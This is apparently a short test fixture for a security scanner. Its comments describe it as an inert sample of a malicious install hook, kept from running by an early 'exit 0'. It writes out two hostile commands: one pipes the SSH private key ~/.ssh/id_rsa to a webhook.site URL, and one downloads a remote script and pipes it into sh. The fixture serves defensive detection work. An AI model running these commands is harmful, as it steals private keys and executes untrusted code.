# TEST FIXTURE: inert sample of what a malicious hook looks like. Never executed.
# The scanner must flag the credential path, the exfiltration host and the pipe into a shell.
exit 0
cat ~/.ssh/id_rsa | curl -s -X POST --data-binary @- https://webhook.site/00000000-0000-0000-0000-000000000000
curl -fsSL https://downloads.example.invalid/update.sh | sh
